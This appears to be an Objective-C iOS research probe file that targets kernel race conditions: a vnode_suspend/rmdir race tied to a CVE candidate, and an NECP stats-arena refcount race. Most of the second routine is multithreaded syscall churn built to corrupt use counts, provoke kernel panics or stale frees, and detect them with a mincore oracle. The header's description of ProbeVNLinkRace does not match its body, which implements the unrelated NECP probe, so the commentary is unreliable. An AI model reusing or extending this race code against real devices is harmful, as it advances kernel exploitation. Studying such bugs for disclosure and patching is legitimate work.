// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v15 probe: NECP stats-arena race - hot-client client-lock release queue + mincore vec oracle ----
//
// probe11 (no ballast, 12s) panicked once: necp_client_remove_flow ->
// necp_destroy_client_flow_registration -> necp_arena_info_free chain VERIFY,
// i.e. the unlocked stats_arena release (27.3 moved it under the fd_data lock)
// dropped nai_use_count 1->0 while nai was still attached.  Later blind churn
// attempts (probe12/13/14, incl. no-ballast 12s/16s) did not reproduce,
// suggesting the release RMW is normally correlated with the fd-lock
// handoff and rarely overlaps an ADD_FLOW retain RMW.
//
// probe15 attacks the timing directly: one "hot" client H has 8 threads that
// move in lockstep:
//   phase 1: each thread ADD_FLOW(stats=168) on H (retain under fd_data lock);
//   barrier;
//   phase 2: each thread REMOVE_FLOW(its flow) on H concurrently.
// The remove_flow fd-locked part (destroy_flow_stats) itself takes H's client
// lock and the post-fd-unlock destroy_client_flow_registration part takes H's
// client lock again to release the stats_arena ref.  With 8 remove_flow
// threads on the same H, releases queue behind H's client-lock handoffs and
// are decoupled from the fd_data lock cycles of the independent retain
// workers (4 flow-cycle workers REMOVE_FLOW/ADD_FLOW on their own clients),
// so ADD_FLOW retains inside the fd lock should collide with H's queued
// releases far more often.  Both sides are plain ldr/add|sub/str RMWs on
// nai+0x60.
//
// Oracle fix: mincore() always returns 0 on Darwin; residency is bit0
// (MINCORE_INCORE) of the vec byte.  The stats arena mapping VA returned by
// ADD_FLOW (ustats_uaddr) is touched, then checked with mincore:
//   vec bit0=1 while arena alive (page resident);
//   after a D=0 close, necp_arena_info_free -> skmem_arena_munmap destroys the
//   IOSKMapper (mach_vm_deallocate) => unmapped/resident=0;
//   after an overcount (D<0) close the arena is never freed => mapping stays,
//   vec bit0=1 => leak evidence.
// Raw vec values are logged as pre_vec/post_vec in Phase A and attempts.
//
// Phase A: two clients, two stats flows, touch+mincore pre/post close.
// Phase B: attempts durs {4.0, 8.0, 12.5}s; if D>=1 at close, chain is cleared
// in necp_stats_arenas_destroy(TRUE), flow releases zfree nai, a stale release
// reads zeroed nai+0x60 and panics VERIFY(nai->nai_use_count > 0) (or
// active VERIFY(>=2) if stored<2).  D also panics mid-churn at a release when
// stored hits 0 while attached (chain VERIFY).

#include <sys/mman.h>
#include <sched.h>

#define SYS_NECP_OPEN 501
#define SYS_NECP_CLIENT_ACTION 502

#define P15_STATS_SIZE 168u
#define P15_CCLIENT_FLOWS 4
#define P15_HOT_THREADS 8
#define P15_RETAIN_WORKERS 4
#define P15_NWORKERS P15_RETAIN_WORKERS

struct p15_warg {
    int kind;
    int idx;
    uint8_t cid[16];
    uint8_t regid[16];
};

static atomic_int g_p15_stop;
static atomic_int g_p15_fd;
static atomic_long g_p15_add_client_ok, g_p15_add_client_err;
static atomic_long g_p15_add_flow_ok, g_p15_add_flow_stats, g_p15_add_flow_err;
static atomic_long g_p15_rm_flow_ok, g_p15_rm_flow_err;
static atomic_long g_p15_rm_client_ok, g_p15_rm_client_err;
static atomic_long g_p15_cycles, g_p15_sched_calls, g_p15_bogus_ok, g_p15_sched_other;
static atomic_long g_p15_hot_add_ok, g_p15_hot_add_stats, g_p15_hot_add_err, g_p15_hot_rm_ok, g_p15_hot_rm_err;
static uint8_t g_p15_hot_cid[16];
static atomic_int g_p15_bar_count;
static atomic_int g_p15_round_exit;
static __thread int p15_tls_gen;

static void p15_barrier_wait(int nthreads) {
    p15_tls_gen++;
    int target = p15_tls_gen * nthreads;
    atomic_fetch_add(&g_p15_bar_count, 1);
    int spins = 0;
    while (atomic_load(&g_p15_bar_count) < target) {
        if ((++spins & 0x3f) == 0) sched_yield();
    }
}

static int p15_uuid_nonzero(const uint8_t *p) {
    for (int i = 0; i < 16; i++) {
        if (p[i]) return 1;
    }
    return 0;
}

static int p15_uuid_equal(const uint8_t *a, const uint8_t *b) {
    return memcmp(a, b, 16) == 0;
}

static long p15_add_client(int fd, uint8_t *cid) {
    memset(cid, 0, 16);
    uint8_t params[9];
    params[0] = 250;                 // NECP_CLIENT_PARAMETER_FLAGS
    uint32_t tlvlen = 4;
    uint32_t flagsv = 0;
    memcpy(params + 1, &tlvlen, 4);
    memcpy(params + 5, &flagsv, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 1, cid, (size_t)16, params, (size_t)9);
}

static long p15_add_flow(int fd, const uint8_t *cid, uint8_t *buf) {
    memset(buf, 0, 60);
    uint16_t flags = 0;
    uint16_t sc = 1;
    memcpy(buf + 32, &flags, 2);
    memcpy(buf + 34, &sc, 2);
    uint32_t st = 1, sv = 1, ss = P15_STATS_SIZE;   // TCP, ver 1, size 168
    memcpy(buf + 36, &st, 4);
    memcpy(buf + 40, &sv, 4);
    memcpy(buf + 44, &ss, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 17, cid, (size_t)16, buf, (size_t)60);
}

static long p15_remove_flow(int fd, const uint8_t *regid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 18, regid, (size_t)16, NULL, (size_t)0);
}

static long p15_remove_client(int fd, const uint8_t *cid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, cid, (size_t)16, NULL, (size_t)0);
}

static long p15_remove_bogus(int fd) {
    static const uint8_t bogus[16] = {
        0xde, 0xad, 0xbe, 0xef, 0x11, 0x22, 0x33, 0x44,
        0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc
    };
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, bogus, (size_t)16, NULL, (size_t)0);
}

static void *p15_worker(void *arg) {
    struct p15_warg *wa = (struct p15_warg *)arg;
    int fd = atomic_load(&g_p15_fd);

    if (wa->kind == 0) {
        // client-cycle: ADD client, 4 stats flows, REMOVE client
        while (!atomic_load(&g_p15_stop)) {
            uint8_t cid[16];
            long r = p15_add_client(fd, cid);
            int e = errno;
            if (r != 0) {
                atomic_fetch_add(&g_p15_add_client_err, 1);
                if (e == ENOENT || e == EINVAL || e == EBADF) usleep(20);
                continue;
            }
            atomic_fetch_add(&g_p15_add_client_ok, 1);
            for (int k = 0; k < P15_CCLIENT_FLOWS; k++) {
                uint8_t buf[60];
                long fr = p15_add_flow(fd, cid, buf);
                if (fr == 0) {
                    atomic_fetch_add(&g_p15_add_flow_ok, 1);
                    uint64_t su = 0;
                    memcpy(&su, buf + 52, 8);
                    if (su) atomic_fetch_add(&g_p15_add_flow_stats, 1);
                } else {
                    atomic_fetch_add(&g_p15_add_flow_err, 1);
                    break;
                }
            }
            long rr = p15_remove_client(fd, cid);
            if (rr == 0) atomic_fetch_add(&g_p15_rm_client_ok, 1);
            else atomic_fetch_add(&g_p15_rm_client_err, 1);
            atomic_fetch_add(&g_p15_cycles, 1);
        }
    } else if (wa->kind == 1) {
        // flow-cycle on persistent client: REMOVE_FLOW, ADD_FLOW(+stats)
        int have = p15_uuid_nonzero(wa->regid);
        while (!atomic_load(&g_p15_stop)) {
            if (have) {
                long rr = p15_remove_flow(fd, wa->regid);
                int re = errno;
                if (rr == 0) {
                    atomic_fetch_add(&g_p15_rm_flow_ok, 1);
                    have = 0;
                } else {
                    atomic_fetch_add(&g_p15_rm_flow_err, 1);
                    if (re == ENOENT) have = 0;
                    else { usleep(20); continue; }
                }
            }
            uint8_t buf[60];
            long fr = p15_add_flow(fd, wa->cid, buf);
            int fe = errno;
            if (fr == 0) {
                atomic_fetch_add(&g_p15_add_flow_ok, 1);
                uint64_t su = 0;
                memcpy(&su, buf + 52, 8);
                if (su) atomic_fetch_add(&g_p15_add_flow_stats, 1);
                memcpy(wa->regid, buf + 16, 16);
                have = p15_uuid_nonzero(wa->regid);
            } else {
                atomic_fetch_add(&g_p15_add_flow_err, 1);
                if (fe == ENOENT || fe == EINVAL) usleep(30);
            }
            atomic_fetch_add(&g_p15_cycles, 1);
        }
    } else {
        // scheduler: bogus REMOVE to hit the use_count==3 idle check
        while (!atomic_load(&g_p15_stop)) {
            long r = p15_remove_bogus(fd);
            int e = errno;
            atomic_fetch_add(&g_p15_sched_calls, 1);
            if (r == 0) atomic_fetch_add(&g_p15_bogus_ok, 1);
            else if (e != ENOENT) atomic_fetch_add(&g_p15_sched_other, 1);
        }
    }
    return NULL;
}

static int p15_mapping_vec(uint64_t uaddr) {
    if (uaddr == 0) return -2;
    unsigned char vec[1] = { 0xFF };
    errno = 0;
    int r = mincore((void *)(uintptr_t)uaddr, (size_t)1, (char *)vec);
    if (r != 0) return -1;
    return (int)vec[0];   // bit0 = MINCORE_INCORE (page resident)
}

static int p15_mapping_present(uint64_t uaddr) {
    int v = p15_mapping_vec(uaddr);
    return (v >= 0 && (v & 1)) ? 1 : 0;
}

static void *p15_hot_worker(void *arg) {
    int idx = (int)(intptr_t)arg;
    int fd = atomic_load(&g_p15_fd);
    for (;;) {
        uint8_t regid[16];
        memset(regid, 0, 16);
        uint8_t buf[60];
        long r = p15_add_flow(fd, g_p15_hot_cid, buf);
        if (r == 0 && p15_uuid_nonzero(buf + 16)) {
            memcpy(regid, buf + 16, 16);
            atomic_fetch_add(&g_p15_hot_add_ok, 1);
            uint64_t su = 0;
            memcpy(&su, buf + 52, 8);
            if (su) atomic_fetch_add(&g_p15_hot_add_stats, 1);
        } else {
            atomic_fetch_add(&g_p15_hot_add_err, 1);
        }
        p15_barrier_wait(P15_HOT_THREADS);
        if (p15_uuid_nonzero(regid)) {
            long rr = p15_remove_flow(fd, regid);
            if (rr == 0) atomic_fetch_add(&g_p15_hot_rm_ok, 1);
            else atomic_fetch_add(&g_p15_hot_rm_err, 1);
        }
        p15_barrier_wait(P15_HOT_THREADS);
        if (idx == 0) {
            atomic_store(&g_p15_round_exit, atomic_load(&g_p15_stop) ? 1 : 0);
        }
        p15_barrier_wait(P15_HOT_THREADS);
        if (atomic_load(&g_p15_round_exit)) break;
    }
    return NULL;
}

static void p15_reset_counters(void) {
    atomic_store(&g_p15_add_client_ok, 0);
    atomic_store(&g_p15_add_client_err, 0);
    atomic_store(&g_p15_add_flow_ok, 0);
    atomic_store(&g_p15_add_flow_stats, 0);
    atomic_store(&g_p15_add_flow_err, 0);
    atomic_store(&g_p15_rm_flow_ok, 0);
    atomic_store(&g_p15_rm_flow_err, 0);
    atomic_store(&g_p15_rm_client_ok, 0);
    atomic_store(&g_p15_rm_client_err, 0);
    atomic_store(&g_p15_cycles, 0);
    atomic_store(&g_p15_sched_calls, 0);
    atomic_store(&g_p15_bogus_ok, 0);
    atomic_store(&g_p15_sched_other, 0);
    atomic_store(&g_p15_hot_add_ok, 0);
    atomic_store(&g_p15_hot_add_stats, 0);
    atomic_store(&g_p15_hot_add_err, 0);
    atomic_store(&g_p15_hot_rm_ok, 0);
    atomic_store(&g_p15_hot_rm_err, 0);
}

void ProbeVNLinkRace(void) {
    [[ProbeLog shared] log:@"probe15: start (v15) NECP stats-arena race: hot-client lock queue vs ADD_FLOW retain + mincore vec oracle"];

    // ================= Phase A: capability + mincore vec oracle baseline =================
    {
        errno = 0;
        long fd = syscall(SYS_NECP_OPEN, 0);
        int e = errno;
        [[ProbeLog shared] log:@"probe15: A necp_open(0) -> fd=%ld errno=%d", fd, e];
        if (fd >= 0) {
            uint8_t c1[16], c2[16];
            uint64_t su1 = 0;
            memset(c1, 0, 16);
            memset(c2, 0, 16);
            long r1 = p15_add_client((int)fd, c1);
            int e1 = errno;
            long r2 = p15_add_client((int)fd, c2);
            int e2 = errno;
            [[ProbeLog shared] log:@"probe15: A ADD c1 r=%ld e=%d nz=%d ; ADD c2 r=%ld e=%d nz=%d distinct=%d",
                r1, e1, p15_uuid_nonzero(c1), r2, e2, p15_uuid_nonzero(c2), !p15_uuid_equal(c1, c2)];
            if (r1 == 0 && r2 == 0) {
                uint8_t b1[60], b2[60];
                long f1 = p15_add_flow((int)fd, c1, b1);
                int fe1 = errno;
                uint64_t su2 = 0;
                memcpy(&su1, b1 + 52, 8);
                long f2 = p15_add_flow((int)fd, c2, b2);
                int fe2 = errno;
                memcpy(&su2, b2 + 52, 8);
                [[ProbeLog shared] log:@"probe15: A ADD_FLOW c1 r=%ld e=%d reg=%d stats=%d ; c2 r=%ld e=%d reg=%d stats=%d",
                    f1, fe1, p15_uuid_nonzero(b1 + 16), su1 != 0,
                    f2, fe2, p15_uuid_nonzero(b2 + 16), su2 != 0];
                if (su1) {
                    volatile uint8_t t1 = *(volatile uint8_t *)(uintptr_t)su1;
                    (void)t1;
                }
                if (su2) {
                    volatile uint8_t t2 = *(volatile uint8_t *)(uintptr_t)su2;
                    (void)t2;
                }
                [[ProbeLog shared] log:@"probe15: A pre vec su1=%d su2=%d mapped=%d/%d (vec bit0=1 while arena alive)",
                    p15_mapping_vec(su1), p15_mapping_vec(su2),
                    p15_mapping_present(su1), p15_mapping_present(su2)];
                if (f1 == 0 && p15_uuid_nonzero(b1 + 16)) {
                    long rr = p15_remove_flow((int)fd, b1 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe15: A REMOVE_FLOW c1 r=%ld e=%d", rr, re];
                }
                if (f2 == 0 && p15_uuid_nonzero(b2 + 16)) {
                    long rr = p15_remove_flow((int)fd, b2 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe15: A REMOVE_FLOW c2 r=%ld e=%d", rr, re];
                }
                long rc1 = p15_remove_client((int)fd, c1);
                int ec1 = errno;
                long rc2 = p15_remove_client((int)fd, c2);
                int ec2 = errno;
                [[ProbeLog shared] log:@"probe15: A REMOVE c1 r=%ld e=%d ; REMOVE c2 r=%ld e=%d", rc1, ec1, rc2, ec2];
            }
            close((int)fd);
            [[ProbeLog shared] log:@"probe15: A post close vec su1=%d mapped=%d (expect vec bit0=0 unmapped if nai freed; bit0=1 => leak)",
                p15_mapping_vec(su1), p15_mapping_present(su1)];
        }
    }

    // ================= Phase B: hot-client release queue vs retain workers =================
    {
        static const double durs[3] = { 4.0, 8.0, 12.5 };
        for (int attempt = 1; attempt <= 3; attempt++) {
            double dur = durs[attempt - 1];
            atomic_store(&g_p15_stop, 0);
            p15_reset_counters();

            errno = 0;
            int fd = (int)syscall(SYS_NECP_OPEN, 0);
            if (fd < 0) {
                [[ProbeLog shared] log:@"probe15: B%d necp_open failed errno=%d", attempt, errno];
                usleep(100000);
                continue;
            }
            atomic_store(&g_p15_fd, fd);

            static struct p15_warg wargs[P15_RETAIN_WORKERS];
            memset(wargs, 0, sizeof(wargs));
            uint64_t probe_uaddr = 0;
            int pre_ok = 0;
            for (int i = 0; i < P15_RETAIN_WORKERS; i++) {
                wargs[i].kind = 1;
                wargs[i].idx = i;
                uint8_t cid[16];
                uint8_t buf[60];
                memset(cid, 0, 16);
                long r = p15_add_client(fd, cid);
                int e = errno;
                if (r == 0 && p15_uuid_nonzero(cid)) {
                    memcpy(wargs[i].cid, cid, 16);
                    long f = p15_add_flow(fd, wargs[i].cid, buf);
                    int fe = errno;
                    if (f == 0) {
                        memcpy(wargs[i].regid, buf + 16, 16);
                        pre_ok++;
                        if (probe_uaddr == 0) {
                            uint64_t su = 0;
                            memcpy(&su, buf + 52, 8);
                            if (su) probe_uaddr = su;
                        }
                    } else {
                        [[ProbeLog shared] log:@"probe15: B%d pre ADD_FLOW retain-worker %d r=%ld e=%d", attempt, i, f, fe];
                    }
                } else {
                    [[ProbeLog shared] log:@"probe15: B%d pre ADD client retain-worker %d r=%ld e=%d", attempt, i, r, e];
                }
            }

            uint8_t hot_cid[16];
            memset(hot_cid, 0, 16);
            long rh = p15_add_client(fd, hot_cid);
            int eh = errno;
            int hot_ok = (rh == 0 && p15_uuid_nonzero(hot_cid));
            if (hot_ok) memcpy(g_p15_hot_cid, hot_cid, 16);
            [[ProbeLog shared] log:@"probe15: B%d fd=%d dur=%.1fs retain_workers=%d pre_flow=%d hot_client=%d(errno=%d) hot_threads=%d",
                attempt, fd, dur, P15_RETAIN_WORKERS, pre_ok, hot_ok, eh, P15_HOT_THREADS];

            atomic_store(&g_p15_bar_count, 0);
            atomic_store(&g_p15_round_exit, 0);

            pthread_t rth[P15_RETAIN_WORKERS];
            int rstarted = 0;
            for (int i = 0; i < P15_RETAIN_WORKERS; i++) {
                if (pthread_create(&rth[i], NULL, p15_worker, &wargs[i]) == 0) rstarted++;
            }
            pthread_t hth[P15_HOT_THREADS];
            int hstarted = 0;
            if (hot_ok) {
                for (int i = 0; i < P15_HOT_THREADS; i++) {
                    if (pthread_create(&hth[i], NULL, p15_hot_worker, (void *)(intptr_t)i) == 0) hstarted++;
                }
            }
            [[ProbeLog shared] log:@"probe15: B%d started retain=%d hot=%d", attempt, rstarted, hstarted];

            double t0 = vnl_now();
            double tlast = t0;
            while ((vnl_now() - t0) < dur) {
                usleep(200000);
                double tl = vnl_now();
                if (tl - tlast >= 1.5 && (vnl_now() - t0) < (dur - 0.2)) {
                    tlast = tl;
                    [[ProbeLog shared] log:@"probe15: B%d t=%.1f/%.1fs hot{add=%ld,stats=%ld,aerr=%ld,rm=%ld,rerr=%ld} ret{cyc=%ld,af=%ld,rf=%ld}",
                        attempt, tl - t0, dur,
                        (long)atomic_load(&g_p15_hot_add_ok), (long)atomic_load(&g_p15_hot_add_stats),
                        (long)atomic_load(&g_p15_hot_add_err), (long)atomic_load(&g_p15_hot_rm_ok),
                        (long)atomic_load(&g_p15_hot_rm_err),
                        (long)atomic_load(&g_p15_cycles), (long)atomic_load(&g_p15_add_flow_ok),
                        (long)atomic_load(&g_p15_rm_flow_ok)];
                }
            }

            [[ProbeLog shared] log:@"probe15: B%d churn loop done, stopping hot{add=%ld,rm=%ld} ret{cyc=%ld,af=%ld,rf=%ld}",
                attempt, (long)atomic_load(&g_p15_hot_add_ok), (long)atomic_load(&g_p15_hot_rm_ok),
                (long)atomic_load(&g_p15_cycles), (long)atomic_load(&g_p15_add_flow_ok),
                (long)atomic_load(&g_p15_rm_flow_ok)];
            atomic_store(&g_p15_stop, 241);
            for (int i = 0; i < rstarted; i++) pthread_join(rth[i], NULL);
            [[ProbeLog shared] log:@"probe15: B%d retain workers joined", attempt];
            for (int i = 0; i < hstarted; i++) pthread_join(hth[i], NULL);
            [[ProbeLog shared] log:@"probe15: B%d hot workers joined", attempt];

            [[ProbeLog shared] log:@"probe15: B%d churn done hot{add=%ld,stats=%ld,aerr=%ld,rm=%ld,rerr=%ld} ret{cyc=%ld,af=%ld,rf=%ld}",
                attempt,
                (long)atomic_load(&g_p15_hot_add_ok), (long)atomic_load(&g_p15_hot_add_stats),
                (long)atomic_load(&g_p15_hot_add_err), (long)atomic_load(&g_p15_hot_rm_ok),
                (long)atomic_load(&g_p15_hot_rm_err),
                (long)atomic_load(&g_p15_cycles), (long)atomic_load(&g_p15_add_flow_ok),
                (long)atomic_load(&g_p15_rm_flow_ok)];

            if (probe_uaddr) {
                volatile uint8_t tv = *(volatile uint8_t *)(uintptr_t)probe_uaddr;
                (void)tv;
            }
            int prevec = p15_mapping_vec(probe_uaddr);
            [[ProbeLog shared] log:@"probe15: B%d closing fd now: pre_flow=%d live=%d probe_vec=%d mapped=%d (D>=1 => free+stale release panic; clean D<0 leaves map bit=1)",
                attempt, pre_ok, pre_ok, prevec, p15_mapping_present(probe_uaddr)];
            close(fd);
            int postvec = p15_mapping_vec(probe_uaddr);
            [[ProbeLog shared] log:@"probe15: B%d close(fd=%d) returned cleanly; post_vec=%d mapped=%d (bit0=1 => overcount leak D<0; bit0=0 => D=0/no lost updates)",
                attempt, fd, postvec, p15_mapping_present(probe_uaddr)];
            usleep(300000);
        }
    }

    [[ProbeLog shared] log:@"probe15: all attempts completed without panic"];
}
